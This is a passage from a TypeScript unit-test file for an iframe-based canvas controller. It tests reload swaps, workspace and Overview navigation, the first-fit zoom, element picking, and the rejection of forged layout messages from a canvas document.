      layerEvent("pointermove", { clientX: 100, clientY: 100, buttons: 0 });
      h.nextFrame();
      const before = h.board.style.transform;
      layerEvent("pointerdown", { clientX: 100, clientY: 100 });
      layerEvent("pointermove", { clientX: 130, clientY: 90 });
      layerEvent("pointerup", { clientX: 130, clientY: 90, buttons: 0 });
      expect(asked()).toEqual([]);
      expect(h.board.style.transform).not.toBe(before);
      vi.advanceTimersByTime(RELOAD_HOLD_MS);
      expect(h.boardFrames).toEqual([h.current()]);
      layerEvent("pointerdown", { clientX: 100, clientY: 100 });
      expect(asked()).toEqual(["text-press"]);
    } finally { h.controller.dispose(); }
  });

  // The first layout's search for a resting pointer's target finds nothing over an inert iframe.
  it("asks for the hover under a resting pointer again at the swap", async () => {
    const h = shown();
    const hoverAts = () => h.current().contentWindow.postMessage.mock.calls.map(call => call[0] as { type: string }).filter(message => message.type === "hover-at");
    try {
      h.controller.command("reload");
      h.layout({ document: "two", height: 900 });
      h.layout({ document: "two", height: 900, viewport: 900 });
      for (let i = 0; i < 6; i++) await Promise.resolve();
      expect(hoverAts()).toEqual([]);
      (h.doc as { elementFromPoint?: () => unknown }).elementFromPoint = () => h.current();
      vi.advanceTimersByTime(RELOAD_HOLD_MS);
      for (let i = 0; i < 6; i++) await Promise.resolve();
      expect(hoverAts()).toHaveLength(1);
    } finally { h.controller.dispose(); }
  });

  it("leaves no iframe when the canvas closes mid-reload", () => {
    const h = shown();
    try {
      h.controller.command("reload");
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 1, canvases: [h.other] }]);
      expect(h.state().open).toBeNull();
      expect(h.boardFrames).toEqual([]);
    } finally { h.controller.dispose(); }
  });

  // Both iframes are inert, so a press over the canvas lands on the board: it is not a margin press.
  it("a click or right-click on the board while the old iframe stays keeps the selection and opens no menu", () => {
    const h = shown();
    try {
      h.select(1, { document: "one" });
      h.controller.command("reload");
      h.viewport.dispatchEvent(Object.assign(new Event("click"), { button: 0 }));
      rightClick(h);
      expect(h.state().selection).not.toBeNull();
      settle(h, 900, { document: "two" });
      h.viewport.dispatchEvent(Object.assign(new Event("click"), { button: 0 }));
      expect(h.state().selection).toBeNull();
    } finally { h.controller.dispose(); }
  });

  it("a pick, Capture area and the Space hand go on across the old iframe's stay", () => {
    const h = shown();
    try {
      h.controller.pick();
      h.controller.command("reload");
      const next = h.current();
      h.layout({ document: "two", height: 900 });
      expect(next.contentWindow.postMessage).toHaveBeenCalledWith(expect.objectContaining({ type: "pick-start", document: "two" }), "*");
      expect(h.boardFrames).toHaveLength(2);
      h.layout({ document: "two", height: 900, viewport: 900 });
      vi.advanceTimersByTime(RELOAD_HOLD_MS);
      expect(h.state().picking).toBe(true);
      expect(h.boardFrames).toEqual([next]);
      expect(next).toMatchObject({ inert: false, style: { pointerEvents: "none" } });
      h.controller.cancelPick();
      h.controller.startCapture();
      h.controller.command("reload");
      expect(h.state().capturing).toBe(true);
      expect(h.boardFrames).toHaveLength(2);
      settle(h, 900, { document: "three" });
      expect(h.state().capturing).toBe(true);
      expect(h.boardFrames).toEqual([h.current()]);
      h.controller.cancelCapture();
      h.controller.command("reload");
      // The hand layer sits above both iframes.
      h.host.dispatchEvent(Object.assign(new Event("keydown", { cancelable: true }), { code: "Space", key: " " }));
      expect(h.layer.hidden).toBe(false);
      expect(h.boardFrames).toHaveLength(2);
      settle(h, 900, { document: "four" });
      expect(h.boardFrames).toEqual([h.current()]);
    } finally { h.controller.dispose(); }
  });
});

describe("feedback navigation callbacks", () => {
  afterEach(() => vi.unstubAllGlobals());

  it("tells `opened` once the open ran, and at once when the canvas is already shown", () => {
    const h = selectionHarness();
    try {
      const opened = vi.fn(() => expect(h.state().open?.canvas).toBe(".doan/canvases/b.html"));
      h.controller.openCanvas("/repo", h.other, undefined, { opened });
      expect(opened).toHaveBeenCalledTimes(1);
      h.controller.openCanvas("/repo", h.other, undefined, { opened });
      expect(opened).toHaveBeenCalledTimes(2);
    } finally { h.controller.dispose(); }
  });

  it("tells `shown` once the Overview is shown, at once when it already is", () => {
    const h = selectionHarness();
    try {
      const shown = vi.fn(() => expect(h.state().open).toBeNull());
      h.controller.showOverview(shown);
      expect(shown).toHaveBeenCalledTimes(1);
      h.controller.showOverview(shown);
      expect(shown).toHaveBeenCalledTimes(2);
    } finally { h.controller.dispose(); }
  });
});

it("opens an explicit Overview in one workspace transition", () => {
  const { controller, row, changed } = loadedController();
  try {
    controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [row] }, { path: "/other", kind: "list", servedRev: 0, canvases: [row] }]);
    controller.remember("/other", { canvas: row.path, view: { x: 1, y: 2, scale: 1 } });
    const entered = vi.fn();
    controller.openWorkspace("/other", entered, false, undefined, true);
    expect(entered).toHaveBeenCalledOnce();
    expect(changed.mock.calls.at(-1)?.[0].open).toBeNull();
  } finally { controller.dispose(); }
});

// ARCHITECTURE §7 'Memory': the Overview is where a problem root shows its overlay.
const problemKinds = ["notFound", "uninitialized", "error", "cliError"] as const;
const problemEntry = (path: string, kind: typeof problemKinds[number]): FolderEntry =>
  kind === "error" ? { path, kind, message: "bad config", config: `${path}/.doan/config.json` } : kind === "cliError" ? { path, kind, reason: "cli failed" } : { path, kind };

it.each(problemKinds)("enters the Overview of a %s root and clears the canvas", kind => {
  const h = loadedController();
  try {
    const repo: FolderEntry = { kind: "list", path: "/repo", servedRev: 0, canvases: [h.row] };
    h.controller.updateEntries([repo, problemEntry("/problem", kind)]);
    h.controller.settleFit();
    const entered = vi.fn(), unavailable = vi.fn();
    h.controller.openWorkspace("/problem", entered, false, unavailable, true);
    expect(entered).toHaveBeenCalledExactlyOnceWith("/problem");
    expect(unavailable).not.toHaveBeenCalled();
    expect(h.changed.mock.lastCall?.[0].open).toBeNull();
    expect(h.controller.memory()["/repo"]?.canvas).toBe(h.row.path);
  } finally { h.controller.dispose(); }
});

it.each(problemKinds)("enters the Overview of a %s root once its read settles", kind => {
  const h = loadedController();
  try {
    const repo: FolderEntry = { kind: "list", path: "/repo", servedRev: 0, canvases: [h.row] };
    h.controller.updateEntries([repo, { path: "/problem", kind: "loading" }]);
    const entered = vi.fn();
    h.controller.openWorkspace("/problem", entered, false, undefined, true);
    expect(entered).not.toHaveBeenCalled();
    h.controller.updateEntries([repo, problemEntry("/problem", kind)]);
    expect(entered).toHaveBeenCalledExactlyOnceWith("/problem");
    expect(h.changed.mock.lastCall?.[0].open).toBeNull();
  } finally { h.controller.dispose(); }
});

it("does not enter a problem root's Overview after a newer navigation", () => {
  const h = loadedController();
  try {
    const repo: FolderEntry = { kind: "list", path: "/repo", servedRev: 0, canvases: [h.row] };
    h.controller.updateEntries([repo, { path: "/problem", kind: "loading" }]);
    const entered = vi.fn();
    h.controller.openWorkspace("/problem", entered, false, undefined, true);
    h.controller.openCanvas("/repo", h.row);
    h.controller.updateEntries([repo, { path: "/problem", kind: "notFound" }]);
    expect(entered).not.toHaveBeenCalled();
    expect(h.changed.mock.lastCall?.[0].open?.folder).toBe("/repo");
  } finally { h.controller.dispose(); }
});

it.each(problemKinds)("an Overview open with an unavailable callback enters a %s root once its read settles", kind => {
  const h = loadedController();
  try {
    const repo: FolderEntry = { kind: "list", path: "/repo", servedRev: 0, canvases: [h.row] };
    h.controller.updateEntries([repo, { path: "/problem", kind: "loading" }]);
    const entered = vi.fn(), unavailable = vi.fn();
    h.controller.openWorkspace("/problem", entered, false, unavailable, true);
    h.controller.updateEntries([repo, problemEntry("/problem", kind)]);
    expect(entered).toHaveBeenCalledExactlyOnceWith("/problem");
    expect(unavailable).not.toHaveBeenCalled();
    expect(h.changed.mock.lastCall?.[0].open).toBeNull();
  } finally { h.controller.dispose(); }
});

// A config error keeps the last rendered document (`errorLine`); entering its Overview still clears it.
it("enters the Overview of an error root whose canvas is open", () => {
  const h = loadedController();
  try {
    h.controller.updateEntries([problemEntry("/repo", "error")]);
    expect(h.changed.mock.lastCall?.[0].open?.folder).toBe("/repo");
    const entered = vi.fn();
    h.controller.openWorkspace("/repo", entered, false, undefined, true);
    expect(entered).toHaveBeenCalledExactlyOnceWith("/repo");
    expect(h.changed.mock.lastCall?.[0]).toMatchObject({ open: null, hasFrame: false, error: "" });
  } finally { h.controller.dispose(); }
});

it.each(problemKinds)("a workspace open that would open a canvas does not enter a %s root", kind => {
  const h = loadedController();
  try {
    const repo: FolderEntry = { kind: "list", path: "/repo", servedRev: 0, canvases: [h.row] };
    h.controller.updateEntries([repo, problemEntry("/problem", kind)]);
    const entered = vi.fn();
    h.controller.openWorkspace("/problem", entered);
    h.controller.updateEntries([repo, { path: "/problem", kind: "loading" }]);
    h.controller.openWorkspace("/problem", entered);
    h.controller.updateEntries([repo, problemEntry("/problem", kind)]);
    expect(entered).not.toHaveBeenCalled();
    expect(h.changed.mock.lastCall?.[0].open?.folder).toBe("/repo");
  } finally { h.controller.dispose(); }
});

it("remembers the source view when an explicit canvas opens in another workspace", () => {
  const { controller, row } = loadedController();
  try {
    controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [row] }, { path: "/other", kind: "list", servedRev: 0, canvases: [row] }]);
    controller.settleFit();
    const view = controller.currentView();
    expect(controller.memory()["/repo"]).toBeUndefined();
    controller.openCanvas("/other", row);
    expect(controller.memory()["/repo"]).toEqual({ canvas: row.path, view });
  } finally { controller.dispose(); }
});

it("keeps pan and zoom across a header worktree move and clears the source selection", () => {
  const h = selectionHarness();
  try {
    const other = { ...h.row, url: "http://localhost/other/a.html", id: "branch-copy" };
    h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [h.row] }, { path: "/other", kind: "list", servedRev: 0, canvases: [other] }]);
    h.select(1);
    expect(h.state().selection).not.toBeNull();
    h.controller.zoomTo(1.5);
    h.controller.wheel({ dx: 18, dy: 32, ctrl: false, meta: false, deltaMode: 0 }, { x: 100, y: 100 });
    const view = h.controller.currentView();
    h.controller.openCanvas("/other", other, undefined, { keepView: true });
    h.layout({ href: other.url });
    h.controller.settleFit();
    expect(h.controller.currentView()).toEqual(view);
    expect(h.state().selection).toBeNull();
    expect(h.state().open).toMatchObject({ folder: "/other", row: other });
  } finally { h.controller.dispose(); }
});

it("repicking the current canvas cancels an older waiting worktree selection", () => {
  const { controller, row } = loadedController();
  try {
    controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [row] }, { path: "/waiting", kind: "loading" }]);
    const entered = vi.fn();
    controller.openWorkspace("/waiting", entered);
    controller.openCanvas("/repo", row);
    controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [row] }, { path: "/waiting", kind: "list", servedRev: 0, canvases: [] }]);
    expect(entered).not.toHaveBeenCalled();
    expect(controller.destination("/repo")).toEqual({ root: "/repo", canvas: row.path });
  } finally { controller.dispose(); }
});

it("repicking the current Overview cancels an older waiting worktree selection", () => {
  const { controller, row } = loadedController();
  try {
    controller.showOverview();
    controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [row] }, { path: "/waiting", kind: "loading" }]);
    const entered = vi.fn();
    controller.openWorkspace("/waiting", entered);
    controller.showOverview();
    controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [row] }, { path: "/waiting", kind: "list", servedRev: 0, canvases: [] }]);
    expect(entered).not.toHaveBeenCalled();
  } finally { controller.dispose(); }
});

it("remembers the same-workspace Overview source and restores it after another workspace", () => {
  const { controller, row } = loadedController();
  try {
    controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [row] }, { path: "/other", kind: "list", servedRev: 0, canvases: [] }]);
    const previous = { canvas: ".doan/canvases/old.html", view: { x: 9, y: 8, scale: 2 } };
    controller.remember("/repo", previous);
    controller.wheel({ dx: 25, dy: 40, ctrl: false, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
    controller.wheel({ dx: 0, dy: -20, ctrl: true, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
    const view = controller.currentView();
    expect(controller.memory()["/repo"]).toEqual(previous);
    expect(controller.destination("/repo")).toEqual({ root: "/repo", canvas: row.path });
    controller.showOverview();
    expect(controller.memory()["/repo"]).toEqual({ canvas: row.path, view });
    controller.openWorkspace("/other", () => {});
    controller.openWorkspace("/repo", () => {});
    expect(controller.destination("/repo")).toEqual({ root: "/repo", canvas: row.path });
    expect(controller.currentView()).toEqual(view);
  } finally { controller.dispose(); }
});

it("reports a completed listed iframe link once, excluding reloads and unlisted destinations", () => {
  const h = selectionHarness();
  const visited = vi.fn(() => h.controller.destination("/repo"));
  h.controller.linkedCanvas = visited;
  try {
    h.layout();
    expect(visited).not.toHaveBeenCalled();
    h.layout({ href: h.other.url });
    expect(visited).toHaveBeenCalledExactlyOnceWith("/repo");
    expect(visited.mock.results[0]?.value).toEqual({ root: "/repo", canvas: h.other.path });
    h.layout({ href: h.other.url });
    expect(visited).toHaveBeenCalledTimes(1);
    h.layout({ href: h.other.url.replace("b.html", "unlisted.html") });
    expect(visited).toHaveBeenCalledTimes(1);
  } finally { h.controller.dispose(); }
});

// ARCHITECTURE §3 'Untrusted messages': a canvas can post a layout naming a sibling canvas without navigating; only
// main's committed frame URL makes another canvas the open one.
it("a layout naming another listed canvas moves the open canvas only once main reports the iframe shows it", () => {
  const h = selectionHarness();
  const visited = vi.fn();
  h.controller.linkedCanvas = visited;
  try {
    h.layout({ document: "a1" });
    h.receive({ type: "layout", href: h.other.url, document: "forged", height: 150, frames: [{ id: "intro", x: 0, y: 0, width: 10, height: 10 }, { id: "hero", x: 0, y: 20, width: 10, height: 10 }], truncated: false });
    expect(h.state().open.canvas).toBe(h.row.path);
    // Until main says which document it is, it is no listed canvas: control tools, find and picks refuse it.
    expect(h.state().shown).toBeNull();
    expect(h.state().unlisted).toBe(true);
    expect(h.controller.controlText({ root: "/repo", path: h.row.path, document: "forged" })).toEqual({ outcome: "changed" });
    expect(visited).not.toHaveBeenCalled();
    // A selection in the forged document is still canvas A's for main and `doan active`.
    h.select(1, { href: h.other.url });
    expect(JSON.stringify(h.send.mock.lastCall)).toContain(h.row.path);
    expect(JSON.stringify(h.send.mock.lastCall)).not.toContain(h.other.path);
    // Main still sees canvas A in the iframe.
    h.reportFrames([h.row.url]);
    expect(h.state().open.canvas).toBe(h.row.path);
    expect(visited).not.toHaveBeenCalled();
    // A real link: main's commit can come after the new document's first layout.
    h.reportFrames([h.other.url]);
    expect(h.state().open.canvas).toBe(h.other.path);
    expect(h.state().shown).toBe(h.other.path);
    expect(h.state().unlisted).toBe(false);
    expect(visited).toHaveBeenCalledExactlyOnceWith("/repo");
    h.reportFrames([h.other.url]);
    expect(visited).toHaveBeenCalledTimes(1);
  } finally { h.controller.dispose(); }
});

// The previous iframe's commit says nothing about a new one: a canvas opened from the list cannot name the canvas it
// replaced before main reports its own commit.
it("a newly opened canvas naming the canvas it replaced stays the open one until main reports that commit", () => {
  const h = selectionHarness();
  try {
    h.layout({ document: "a1" });
    h.controller.openCanvas("/repo", h.other);
    h.receive({ type: "layout", href: h.row.url, document: "b-forged", height: 150, frames: [{ id: "intro", x: 0, y: 0, width: 10, height: 10 }], truncated: false });
    expect(h.state().open.canvas).toBe(h.other.path);
    expect(h.state().shown).toBeNull();
  } finally { h.controller.dispose(); }
});

it("opens another canvas of the open root at once, and only tells `opened` for the open canvas itself", () => {
  const h = selectionHarness();
  try {
    const opened = vi.fn();
    h.controller.openCanvas("/repo", h.row, undefined, { opened });
    expect(opened).toHaveBeenCalledOnce();
    expect(h.frames).toHaveLength(1);
    h.controller.openCanvas("/repo", h.other, undefined, { opened });
    expect(opened).toHaveBeenCalledTimes(2);
    expect(h.frames).toHaveLength(2);
    expect(h.state().open.canvas).toBe(h.other.path);
  } finally { h.controller.dispose(); vi.unstubAllGlobals(); }
});

// The first Fit uses the canvas page's board (panel width, or none when folded), not the Overview's;
// later width changes keep the view's top-left.
describe("first Fit", () => {
  function opened(width: number) {
    const host = Object.assign(new EventTarget(), { getSelection: (): Selection | null => null });
    vi.stubGlobal("window", host);
    const frame = Object.assign(new EventTarget(), { contentWindow: { postMessage: vi.fn() }, style: {}, setAttribute: vi.fn(), remove: vi.fn(), replaceWith: vi.fn() });
    vi.stubGlobal("document", { createElement: () => frame });
    const viewport = Object.assign(new EventTarget(), { clientWidth: width, clientHeight: 600, focus: vi.fn(), getBoundingClientRect: () => new DOMRect() });
    const board = { style: { transform: "", visibility: "" }, hidden: true, prepend: vi.fn() };
    const controller = new CanvasController(viewport, board, { append: vi.fn() }, vi.fn(), vi.fn(), fakeLayer(), async () => null, () => () => {});
    const row = { path: ".doan/canvases/a.html", url: "http://localhost/a.html", width: 1200 };
    const other = { ...row, path: ".doan/canvases/b.html", url: "http://localhost/b.html" };
    controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [row, other] }, { path: "/other", kind: "list", servedRev: 0, canvases: [other] }]);
    controller.openCanvas("/repo", row);
    return { controller, viewport, board, row, other };
  }
  const fittedAt = (width: number) => { const h = opened(width); try { return h.board.style.transform; } finally { h.controller.dispose(); } };

  it("is computed again once the canvas page's column is applied", () => {
    const expected = fittedAt(500);
    const h = opened(800);
    try {
      expect(h.board.style.transform).not.toBe(expected);
      h.viewport.clientWidth = 500;
      h.controller.settleFit();
      expect(h.board.style.transform).toBe(expected);
    } finally { h.controller.dispose(); }
  });

  it("settles inside FIT_INSET: the top edge 56px down", () => {
    const h = opened(800);
    try {
      h.viewport.clientWidth = 500;
      h.controller.settleFit();
      expect(h.controller.currentView()).toEqual(fitWidth(1200, { width: 500, height: 600 }, FIT_INSET));
    } finally { h.controller.dispose(); }
  });

  it("settles once: a later width change keeps the view's top-left instead of fitting again", () => {
    const h = opened(800);
    try {
      h.viewport.clientWidth = 500;
      h.controller.settleFit();
      const settled = h.board.style.transform;
      h.viewport.clientWidth = 900;
      h.controller.settleFit();
      expect(h.board.style.transform).toBe(settled);
    } finally { h.controller.dispose(); }
  });

  it("does not replace a view the person moved before it settled, nor a remembered view", () => {
    const h = opened(800);
    try {
      h.controller.wheel({ dx: 40, dy: 10, ctrl: false, meta: false, deltaMode: 0 }, { x: 0, y: 0 });
      const panned = h.board.style.transform;
      h.viewport.clientWidth = 500;
      h.controller.settleFit();
      expect(h.board.style.transform).toBe(panned);
      const view = { x: -8, y: 70, scale: 0.5 };
      h.controller.remember("/other", { canvas: h.other.path, view });
      h.controller.openWorkspace("/other", vi.fn());
      expect(h.controller.currentView()).toEqual(view);
      h.viewport.clientWidth = 700;
      h.controller.settleFit();
      expect(h.controller.currentView()).toEqual(view);
    } finally { h.controller.dispose(); }
  });

  it("a newly opened canvas settles its own first Fit", () => {
    const h = opened(800);
    try {
      h.viewport.clientWidth = 500;
      h.controller.settleFit();
      h.viewport.clientWidth = 800;
      h.controller.openCanvas("/repo", h.other);
      h.viewport.clientWidth = 500;
      h.controller.settleFit();
      expect(h.board.style.transform).toBe(fittedAt(500));
    } finally { h.controller.dispose(); }
  });
});

// Picking and locating never change the selection or what main holds for `doan active`.
describe("picking", () => {
  afterEach(() => { vi.useRealTimers(); vi.unstubAllGlobals(); });
  const posted = (h: ReturnType<typeof selectionHarness>, frame = h.current()) => frame.contentWindow.postMessage.mock.calls.map(c => c[0] as Record<string, unknown>);
  const picks = (h: ReturnType<typeof selectionHarness>, frame = h.current()) => posted(h, frame).filter(m => m.type === "pick-start" || m.type === "pick-cancel");
  const picked = (h: ReturnType<typeof selectionHarness>, over: Record<string, unknown>, frame = h.current()) => h.receive({ type: "picked", pick: 1, document: "doc", ...over }, frame);
  const acked = (h: ReturnType<typeof selectionHarness>, over: Record<string, unknown> = {}) => h.receive({ type: "pick-started", pick: 1, document: "doc", ...over });
  // Pick commands name the document they are for, so the harness's canvas starts with a document token.
  const harness = () => { const h = selectionHarness(); h.layout({ document: "doc" }); return h; };
  const escape = (h: ReturnType<typeof selectionHarness>, over: Record<string, unknown> = {}) => {
    const { target, ...rest } = over;
    const event = Object.assign(new Event("keydown", { cancelable: true }), { key: "Escape", ...rest });
    // dispatchEvent sets `target` to the host; an Esc from a field keeps the field.
    if (target !== undefined) Object.defineProperty(event, "target", { get: () => target });
    h.host.dispatchEvent(event);
    return event;
  };
  const started = (h: ReturnType<typeof selectionHarness>) => {
    const results = vi.fn();
    h.controller.onPicked(results);
    expect(h.controller.pick()).toBe(true);
    return results;
  };

  it("starts with the select tool, and pick publishes picking without changing the tool and sends pick-start on its own seq", () => {
    const h = harness();
    try {
      expect(initialCanvasState()).toMatchObject({ tool: "select", picking: false });
      expect(h.state()).toMatchObject({ tool: "select", picking: false });
      h.select(1);
      started(h);
      expect(h.state().picking).toBe(true);
      expect(picks(h)).toEqual([{ type: "pick-start", document: "doc", seq: 1 }]);
      expect(h.controller.pick()).toBe(true);
      expect(picks(h)).toHaveLength(1);
    } finally { h.controller.dispose(); }
  });

  // A pick must give the same chip as the bubble's Add to message (App's targetAnchor of the selection);
  // a note makes no chip, so the bubble is unavailable for it. Main refuses an empty frame id, so its frame counts as none.
  it("the selection's anchor for Add to message is the pick's anchor for the same target, and a note has none to add", () => {
    const ready = { enabled: true, reason: null };
    const element = { doanId: "pay", selector: '[data-doan-id="pay"]', html: "<button>Pay</button>", text: "Pay" };
    const targets = {
      inFrame: { rect: { x: 1, y: 22, width: 8, height: 4 }, tag: "button", frame: { id: "hero", title: "Hero" }, frameIndex: 1, element, path: [] },
      // A frame inside a frame: the script names the innermost one.
      nested: { rect: { x: 1, y: 22, width: 8, height: 4 }, tag: "button", frame: { id: "card" }, frameIndex: 2, element, path: [{ label: "hero", selector: '[data-doan-frame="hero"]' }, { label: "card", selector: '[data-doan-frame="card"]' }] },
      note: { rect: { x: 40, y: 40, width: 30, height: 10 }, tag: "p", element: { selector: "body > p:nth-of-type(1)", html: "<p>Note</p>" }, path: [] },
      emptyFrame: { rect: { x: 41, y: 41, width: 8, height: 4 }, tag: "button", frame: { id: "" }, frameIndex: 3, element, path: [] },
      emptyFrameItself: { rect: { x: 40, y: 40, width: 30, height: 10 }, tag: "section", frame: { id: "" }, frameIndex: 3, path: [] },
    };
    for (const [name, target] of Object.entries(targets)) {
      const h = harness();
      try {
        h.layout({ document: "doc", frames: [{ id: "intro", x: 0, y: 0, width: 10, height: 10 }, { id: "hero", x: 0, y: 20, width: 10, height: 10 }, { id: "card", x: 0, y: 21, width: 9, height: 6 }, { id: "", x: 40, y: 40, width: 30, height: 10 }] });
        h.select(1, { target });
        const selected = targetAnchor(h.state().selection);
        const results = started(h);
        picked(h, { target });
        const add = bubbleAddAvailability({ capturing: false, anchor: selected, picker: ready, unlisted: null });
        if (name === "note" || name.startsWith("emptyFrame")) {
          expect(results, name).not.toHaveBeenCalled();
          expect(h.state().picking, name).toBe(true);
          expect(add, name).toEqual({ enabled: false, reason: ADD_TO_MESSAGE_OUTSIDE_FRAMES });
        } else {
          expect(results.mock.calls[0]?.[0]?.anchor, name).toEqual(selected);
          expect(add, name).toEqual(ready);
        }
      } finally { h.controller.dispose(); }
    }
  });

  it("a picked element ends picking and hands its anchor and the frames to the callback; the selection stays cleared", () => {
    const h = harness();
    try {
      h.select(1);
      h.send.mockClear();
      const results = started(h);
      results.mockImplementation(() => expect(h.state().picking).toBe(false));
      picked(h, { target: { ...h.target, tag: "button", element: { doanId: "pay", selector: '[data-doan-id="pay"]', html: "<button>" } } });
      expect(results).toHaveBeenCalledExactlyOnceWith({ kind: "picked", anchor: { frame: { id: "hero" }, element: { doanId: "pay", selector: '[data-doan-id="pay"]', tag: "button" } },
        frames: [{ id: "intro", x: 0, y: 0, width: 10, height: 10 }, { id: "hero", x: 0, y: 20, width: 10, height: 10 }] });
      expect(picks(h).at(-1)).toEqual({ type: "pick-cancel", document: "doc", seq: 2 });
      expect(h.state()).toMatchObject({ picking: false, selection: null });
      expect(h.send).toHaveBeenCalledExactlyOnceWith([]);
      picked(h, { target: h.target });
      expect(results).toHaveBeenCalledTimes(1);
    } finally { h.controller.dispose(); }
  });

  it("a picked frame is a frame anchor", () => {
    const h = harness();
    try {
      const results = started(h);
      picked(h, { target: { rect: h.target.rect, tag: "section", frame: { id: "hero", title: "Hero", implements: "x.tsx" }, frameIndex: 1, path: h.target.path } });
      expect(results).toHaveBeenCalledExactlyOnceWith(expect.objectContaining({ kind: "picked", anchor: { frame: { id: "hero", title: "Hero" } } }));
    } finally { h.controller.dispose(); }
  });

  it("a point in a frame becomes an offset from the innermost frame there; outside every frame picking goes on", () => {
    const h = harness();
    try {
      h.layout({ frames: [{ id: "shipping", title: "Shipping", x: 100, y: 200, width: 400, height: 300 }, { id: "card", x: 150, y: 250, width: 100, height: 100 }] });
      const results = started(h);
      picked(h, { point: { x: 50, y: 50 } });
      expect(results).not.toHaveBeenCalled();
      expect(h.state().picking).toBe(true);
      picked(h, { point: { x: 160, y: 260 } });
      expect(results).toHaveBeenCalledExactlyOnceWith(expect.objectContaining({ kind: "picked", anchor: { frame: { id: "card" }, point: { frameId: "card", dx: 10, dy: 10 } } }));
      expect(h.state().picking).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("drops a reply for another pick, from another document, or one that arrives after the pick was cancelled", () => {
    const h = harness();
    try {
      const results = started(h);
      picked(h, { pick: 0, target: h.target });
      picked(h, { target: h.target, href: "http://localhost/t/k/f/.doan/canvases/b.html" });
      expect(results).not.toHaveBeenCalled();
      h.controller.cancelPick();
      expect(results).toHaveBeenCalledExactlyOnceWith({ kind: "cancelled" });
      expect(picks(h).at(-1)).toEqual({ type: "pick-cancel", document: "doc", seq: 2 });
      expect(h.state().picking).toBe(false);
      picked(h, { target: h.target });
      expect(results).toHaveBeenCalledTimes(1);
      h.controller.pick();
      expect(picks(h).at(-1)).toEqual({ type: "pick-start", document: "doc", seq: 3 });
      picked(h, { target: h.target });
      expect(results).toHaveBeenCalledTimes(1);
      picked(h, { pick: 3, target: h.target });
      expect(results).toHaveBeenLastCalledWith(expect.objectContaining({ kind: "picked" }));
    } finally { h.controller.dispose(); }
  });

  it("Esc while picking cancels only the pick, also from an editable target; the selection stays cleared", () => {
    const h = harness();
    try {
      h.select(1);
      const results = started(h);
      const field = Object.assign(new EventTarget(), { localName: "textarea" });
      const event = escape(h, { target: field });
      expect(event.defaultPrevented).toBe(true);
      expect(results).toHaveBeenCalledExactlyOnceWith({ kind: "cancelled" });
      expect(h.state()).toMatchObject({ tool: "select", picking: false, selection: null });
      // The one clear is the pick start's, not the Esc's.
      expect(posted(h).filter(m => m.type === "clear")).toEqual([{ type: "clear", seq: 2 }]);
    } finally { h.controller.dispose(); }
  });

  it("a pick that starts clears the selection before pick-start, tells main once and shows no notice", () => {
    const h = harness();
    try {
      h.select(1);
      h.send.mockClear();
      started(h);
      const sent = posted(h).filter(m => m.type === "clear" || m.type === "pick-start");
      expect(sent).toEqual([{ type: "clear", seq: 2 }, { type: "pick-start", document: "doc", seq: 1 }]);
      expect(h.state()).toMatchObject({ picking: true, selection: null, notice: "" });
      expect(h.send).toHaveBeenCalledExactlyOnceWith([]);
      expect(h.markOf("selected")?.hidden).toBe(true);
      h.select(1);
      h.layout({ seq: 1, document: "doc", selectedRects: [h.target.rect] });
      expect(h.state().selection).toBeNull();
    } finally { h.controller.dispose(); }
  });

  it("a pick without a selection sends no clear and does not tell main", () => {
    const h = harness();
    try {
      started(h);
      expect(posted(h).some(m => m.type === "clear")).toBe(false);
      expect(h.send).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });

  it("a pick that cannot start sends no clear", () => {
    vi.useFakeTimers();
    const h = harness();
    try {
      h.controller.command("reload");
      vi.advanceTimersByTime(FIRST_LAYOUT_TIMEOUT_MS);
      h.current().contentWindow.postMessage.mockClear();
      expect(h.controller.pick()).toBe(false);
      expect(posted(h).some(m => m.type === "clear")).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("after a pick ends or is cancelled the selection stays cleared and the tool before the pick comes back", () => {
    const h = harness();
    try {
      h.select(1);
      started(h);
      h.controller.cancelPick();
      expect(h.state()).toMatchObject({ tool: "select", picking: false, selection: null });
      // In Hand the drawer's frame is the selection a pick drops.
      h.host.dispatchEvent(Object.assign(new Event("keydown", { cancelable: true }), { code: "KeyH", key: "h" }));
      h.controller.selectFrame(1, "hero");
      h.select(3, { target: { rect: { x: 0, y: 20, width: 10, height: 10 }, tag: "section", frame: { id: "hero" }, frameIndex: 1, path: [{ label: "hero", selector: '[data-doan-frame="hero"]' }] } });
      expect(h.state()).toMatchObject({ tool: "hand", selection: expect.objectContaining({ tag: "section" }) });
      started(h);
      expect(h.state().selection).toBeNull();
      picked(h, { pick: 3, target: h.target });
      expect(h.state()).toMatchObject({ tool: "hand", picking: false, selection: null });
    } finally { h.controller.dispose(); }
  });

  it("a pick during a reload drops the selection the new document would have looked for", () => {
    const h = harness();
    try {
      h.select(1);
      h.controller.command("reload");
      started(h);
      expect(h.state()).toMatchObject({ selection: null });
      h.layout({ document: "doc2" });
      expect(posted(h).some(m => m.type === "select-anchor")).toBe(false);
      expect(h.state().selection).toBeNull();
    } finally { h.controller.dispose(); }
  });

  it("an Esc another control already handled, or one during IME composition, does not cancel", () => {
    const h = harness();
    try {
      started(h);
      const handled = Object.assign(new Event("keydown", { cancelable: true }), { key: "Escape" });
      handled.preventDefault();
      h.host.dispatchEvent(handled);
      escape(h, { isComposing: true });
      escape(h, { keyCode: 229 });
      expect(h.state().picking).toBe(true);
    } finally { h.controller.dispose(); }
  });

  // Not picking, an Esc's step is a select-parent the canvas answers later, so assert on the commands sent.
  it("an Esc another control already handled, one during IME composition, or one from a text field takes no Select step", () => {
    const h = harness();
    try {
      h.select(1);
      const handled = Object.assign(new Event("keydown", { cancelable: true }), { key: "Escape" });
      handled.preventDefault();
      h.host.dispatchEvent(handled);
